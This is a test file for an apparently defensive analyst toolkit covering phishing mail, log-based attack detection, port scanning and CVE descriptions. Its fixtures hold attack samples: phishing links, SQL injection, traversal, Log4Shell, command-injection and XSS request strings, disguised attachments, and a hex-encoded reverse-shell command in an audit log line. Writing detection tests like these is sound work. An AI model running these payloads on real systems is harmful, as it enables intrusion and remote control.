"""The analyst's tools: does the answer fit what the input really is?"""
from __future__ import annotations

import asyncio
import io
import socket
import threading
import time
import uuid
import zipfile
from email.message import EmailMessage

import pytest

from app import cve_facts, db, known, logcheck, mailcheck
from app.routers import search, toolkit
from tests.test_investigations import _db_available

OK = "Authentication-Results: mx.giki.edu.pk; spf=pass; dkim=pass; dmarc=pass\n"
NO = "Authentication-Results: mx.giki.edu.pk; spf=fail; dkim=none; dmarc=fail\n"


def mail(body: str, frm="Someone <a@some-company.com>", head="", auth="", to="s@giki.edu.pk") -> dict:
    return mailcheck.read(f"{auth}From: {frm}\nTo: {to}\nSubject: hello\n{head}\n{body}")


def titles(r: dict, weight="strong") -> str:
    return " | ".join(s["title"] + ": " + s["proof"] for s in r["signs"] if s["weight"] == weight)


# ------------------------------------------------------------------ e-mail ---
def test_a_real_notice_full_of_alarming_words_is_not_phishing():
    r = mail("Dear Sir, your loan expires within 2 days. Sign in at https://library.giki.edu.pk to confirm your account.", "Library <l@giki.edu.pk>", auth=OK)
    assert r["verdict"] == "no sign" and "real" in titles(r, "good") and r["iocs"] == []


def test_a_fraud_without_alarming_words_is_seen():
    r = mail("Please have a look when you can.", '"Rector GIKI" <rector.giki@gmail.com>')
    assert r["verdict"] == "suspicious" and "free mail account" in titles(r)


@pytest.mark.parametrize("url, shown, why", [
    ("http://evil.top/x", "https://portal.giki.edu.pk", "shows one address"),
    ("http://giki.edu.pk.evil.top/x", "open", "imitation"),
    ("https://giki.edu.pk@evil.top/x", "open", "behind an @"),
    ("http://93.184.216.34/x", "open", "bare address"),
    ("http://paypa1.com/", "open", "looks like paypal.com"),
    ("http://xn--pypal-4ve.com/", "open", "looks like paypal.com"),       # a Cyrillic letter in paypal
    ("https://www.google.com/url?q=http://gikl.edu.pk/a", "open", "looks like giki.edu.pk"),
])
def test_links_that_lie(url, shown, why):
    r = mail(f'<a href="{url}">{shown}</a>', head="Content-Type: text/html\n")
    assert r["verdict"] in ("suspicious", "phishing") and why in titles(r), r["signs"]


@pytest.mark.parametrize("host", ["www.giki.edu.pk", "fonts.googleapis.com", "someone.github.io", "login.microsoftonline.com", "applebees.com", "metro.pk", "amazon.de",
                                  "bucket.s3.amazonaws.com", "en.wikipedia.org"])
def test_honest_addresses_are_no_imitation(host):
    assert mailcheck.imitates(host, {"giki.edu.pk"}) is None


def test_the_name_of_a_company_with_a_strange_ending():
    assert mailcheck.imitates("paypal.xyz", set()) == "paypal.com" and mailcheck.imitates("giki.org", {"giki.edu.pk"}) == "giki.edu.pk"


def test_a_hidden_body_is_read():
    r = mail("PGEgaHJlZj0iaHR0cDovL2V2aWwudG9wIj5odHRwczovL2dpa2kuZWR1LnBrPC9hPg==", head="Content-Type: text/html\nContent-Transfer-Encoding: base64\n")
    assert "shows one address" in titles(r)


def _with(name: str, data: bytes, text="see the file") -> dict:
    m = EmailMessage()
    m["From"], m["To"], m["Subject"] = "a@some-company.com", "s@giki.edu.pk", "file"
    m.set_content(text)
    m.add_attachment(data, maintype="application", subtype="octet-stream", filename=name)
    return mailcheck.read(m.as_string())


def _zip(*names: str) -> bytes:
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        for n in names:
            z.writestr(n, "x")
    return b.getvalue()


@pytest.mark.parametrize("name, data, why", [
    ("bill.pdf.exe", b"x", "Two endings"), ("photo.jpg", b"MZ\x90\x00", "is a program"), ("a.zip", _zip("in/bill.pdf.js"), "bill.pdf.js"),
    ("offer.docx", _zip("word/vbaProject.bin", "word/document.xml"), "macros"), ("cv\u202efdp.exe", b"x", "hidden character"), ("x.pdf", b"%PDF-1.7 /OpenAction << /JS (x) >>", "script"),
])
def test_attachments_that_run_something(name, data, why):
    r = _with(name, data)
    assert why in titles(r) and r["verdict"] != "no sign", r["signs"]


def test_ordinary_attachments_are_fine():
    for name, data in (("notes.docx", _zip("word/document.xml")), ("photos.zip", _zip("a.jpg", "b.png")), ("x.pdf", b"%PDF-1.7 plain")):
        assert _with(name, data)["verdict"] == "no sign", name


def test_a_header_of_the_sender_does_not_vouch_for_him():
    """Only the topmost Authentication-Results was written by our own server."""
    r = mail("hi", "x@gikl.edu.pk", auth=NO + "Authentication-Results: mx.gikl.edu.pk; dmarc=pass\n")
    assert r["verdict"] == "phishing" and not titles(r, "good")


def test_text_without_headers_says_so():
    r = mailcheck.read("Click http://gikl.edu.pk now")
    assert r["headers"] is False


def test_strange_input_does_not_break_it():
    for raw in ("", "\x00\xff", "From: =?x?q?=?=\n\n", "From: a@b\nContent-Type: multipart/mixed; boundary=x\n\n--x\nContent-Type: text/plain; charset=nope\n\nhi", "From: \udce9@x.y\n\nhi", "a" * 200_000):
        assert mailcheck.read(raw)["verdict"]


# ------------------------------------------------------------------ logs ---
def fails(n: int, ip="203.0.113.9", user="root") -> str:
    return "\n".join(f"Dec 27 10:{i // 60:02}:{i % 60:02} web sshd[1]: Failed password for {user} from {ip} port {i} ssh2" for i in range(n))


LET_IN = "\nDec 27 11:00:00 web sshd[1]: Accepted password for root from 203.0.113.9 port 99 ssh2"


def test_a_typing_mistake_guessing_and_a_break_in_are_three_things():
    assert logcheck.read(fails(1) + LET_IN.replace("root", "ali"))["severity"] == "low"
    assert logcheck.read(fails(30))["severity"] == "high"
    r = logcheck.read(fails(30) + LET_IN)
    assert r["severity"] == "critical" and "30 refused" in r["findings"][0]["why"] and r["findings"][0]["lines"][-1]["no"] == 31


def test_the_order_of_the_lines_counts():
    r = logcheck.read(LET_IN.strip() + "\n" + fails(30))
    assert not any(f["severity"] == "critical" for f in r["findings"])


def test_one_attempt_written_twice_is_one_attempt():
    pam = "Dec 27 10:00:00 web sshd[1]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=203.0.113.9  user=root\n"
    assert logcheck.read((pam + fails(1) + "\n") * 4)["findings"][0]["count"] == 4
    r = logcheck.read("Dec 27 10:00:00 web sshd[1]: message repeated 12 times: [ Failed password for root from 203.0.113.9 port 5 ssh2]")
    assert r["findings"][0]["count"] == 12


def _web(path: str, code=200, ua="Mozilla/5.0") -> str:
    return f'203.0.113.7 - - [27/Dec/2026:10:00:00 +0000] "GET {path} HTTP/1.1" {code} 12 "-" "{ua}"'


@pytest.mark.parametrize("path, what", [
    ("/?id=1%27%20UNION%20SELECT%201", "SQL"), ("/?id=1%2527%2520OR%25201%253D1", "SQL"), ("/?f=..%2f..%2f..%2fetc/passwd", "web folder"),
    ("/?q=$%7Bjndi:ldap://a.b/c%7D", "Log4Shell"), ("/?h=;cat%20/x", "system command"), ("/?q=%3Cscript%3Ealert(1)%3C/script%3E", "browser"), ("/.git/config", "private")])
def test_web_attacks_are_read_through_their_encoding(path, what):
    r = logcheck.read(_web(path))
    assert what in r["findings"][0]["title"] and r["severity"] == "high", r["findings"]
    if what != "Log4Shell":
        assert logcheck.read(_web(path, 403))["severity"] == "medium"


@pytest.mark.parametrize("path", ["/?q=select+a+union+of+workers", "/news/drop-in-prices", "/a/b/../c.css", "/docs/passwd-howto", "/?q=rock+%26+roll", "/it's--fine/page"])
def test_ordinary_requests_are_left_alone(path):
    assert logcheck.read(_web(path))["findings"] == [], logcheck.read(_web(path))["findings"]


def test_words_alone_are_nothing_and_unknown_lines_are_counted():
    r = logcheck.read("Dec 27 10:00:00 web app: elevated temperature, privilege check ok, no malware\nhello there")
    assert r["findings"] == [] and (r["read"], r["unread"]) == (1, 1) and r["unread_examples"][0]["no"] == 2
    assert "does not know this format" in logcheck.read("hello\nthere")["text"]


def test_what_happened_on_the_machine():
    r = logcheck.read("""Dec 27 10:00:00 w useradd[1]: new user: name=x, UID=0, GID=0, home=/root
Dec 27 10:00:01 w systemd[1]: Stopped Security Auditing Service (auditd.service).
Dec 27 10:00:02 w sudo:  bob : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/apt-get update
type=EXECVE msg=audit(1766.1:22): argc=3 a0="bash" a1="-c" a2=62617368202D69203E26202F6465762F7463702F312E322E332E342F3434343420303E2631""")
    assert [f["severity"] for f in r["findings"]] == ["critical", "critical", "high"] and r["unread"] == 0


def test_crafted_text_cannot_keep_the_server_busy():
    t = time.time()
    logcheck.read("\n".join([_web("/?a=union" + "/**/" * 900 + "x"), _web("/" + "../" * 1200), _web("/?" + "'" * 3000), "Dec 27 10:00:00 w sudo: a : COMMAND=" + "curl " * 700, "a" * 100_000] * 20))
    mailcheck.read("From: " + "a." * 20_000 + "\n\n" + "http://a.b/" * 20_000 + "<a href='http://" * 5000)
    assert time.time() - t < 8


# ------------------------------------------------------------------ port scan ---
def test_the_scan_says_open_closed_and_not_known():
    s = socket.create_server(("127.0.0.1", 0))
    port = s.getsockname()[1]
    threading.Thread(target=lambda: [c.close() for c in iter(lambda: s.accept()[0], None)], daemon=True).start()
    old, toolkit._QUICK = toolkit._QUICK, [port]
    try:
        r = toolkit._scan("x", "127.0.0.1", None, "quick")
        assert [p["port"] for p in r["open"]] == [port] and "container" in r["note"]
        toolkit._QUICK = [1]
        assert toolkit._scan("x", "127.0.0.1", None, "quick")["assessment"]["posture"] == "LOW"
    finally:
        toolkit._QUICK = old
    from collections import Counter
    for silent in (Counter(silent=22), Counter(unreachable=22)):
        a = toolkit._assess("10.9.9.9", [], silent)
        assert a["posture"] == "UNKNOWN" and "Nothing can be said" in a["summary"]
    assert "private" in toolkit._scan("8.8.8.8", "8.8.8.8", None, "quick")["error"]


# ------------------------------------------------------------------ CVE facts ---
def test_a_vector_in_words():
    a = cve_facts.vector("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H")
    assert a["remote"] and a["can"] == ["read all data", "change all data", "stop the service"] and "no account" in a["needs"]
    b = cve_facts.vector("CVSS:4.0/AV:L/AC:L/AT:P/PR:L/UI:N/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N")
    assert not b["remote"] and b["can"] == ["stop the service"] and "special conditions" in b["needs"]
    c = cve_facts.vector("(AV:N/AC:L/Au:N/C:P/I:P/A:P)")
    assert c["remote"] and c["can"] == ["read some data", "change some data", "slow the service down"]
    assert cve_facts.vector(None) is None and cve_facts.vector("rubbish") is None


def test_versions_in_words():
    row = {"vendor": "gnu", "product": "a\\/b", "version_start": None, "version_end": None, "version_end_excl": True}
    r = cve_facts.versions([row, {**row, "version_start": "2.34", "version_end": "2.39"}, {**row, "version_start": "1", "version_end": "1", "version_end_excl": False}])
    assert r == [{"vendor": "gnu", "product": "a/b", "versions": ["every version", "2.34 up to 2.39, which is fixed", "1"], "more": 0}]


db_only = pytest.mark.skipif(not _db_available(), reason="no Postgres available")


@db_only
def test_known_addresses_are_found_also_under_their_parent(monkeypatch):
    tag = uuid.uuid4().hex[:8]
    monkeypatch.setattr(known, "_met", lambda v: {i["value"]: {"events": 2, "hosts": ["pc-7"], "last": None} for i in v})

    async def go():
        await db.execute("INSERT INTO watchlist (value, type, severity, reason) VALUES (%(v)s, 'domain', 'high', 'seen before')", {"v": f"{tag}.example"})
        try:
            return await toolkit.check_email(toolkit.MailReq(raw=f"{OK}From: a@fine.example\nTo: s@giki.edu.pk\nSubject: x\n\nhttp://login.{tag}.example/a"))
        finally:
            await db.execute("DELETE FROM watchlist WHERE value = %(v)s", {"v": f"{tag}.example"})
    r = asyncio.run(go())
    i = next(i for i in r["iocs"] if tag in i["value"])
    assert r["verdict"] == "phishing" and i["listed"][0]["info"] == "seen before" and i["met"]["hosts"] == ["pc-7"]


@db_only
def test_an_event_store_that_does_not_answer_is_said(monkeypatch):
    monkeypatch.setattr(known, "_met", lambda v: (_ for _ in ()).throw(OSError("down")))
    r = asyncio.run(toolkit.check_log(toolkit.LogReq(text=fails(12))))
    assert r["searched"] is False and r["severity"] == "high"


@db_only
def test_a_cve_nobody_knows_is_not_described():
    r = asyncio.run(search.entity_cve("cve-2099-99999"))
    assert r["known"] is False and r["meta"] == {} and r["cve_id"] == "CVE-2099-99999" and r["products"] == [] and r["how"] is None
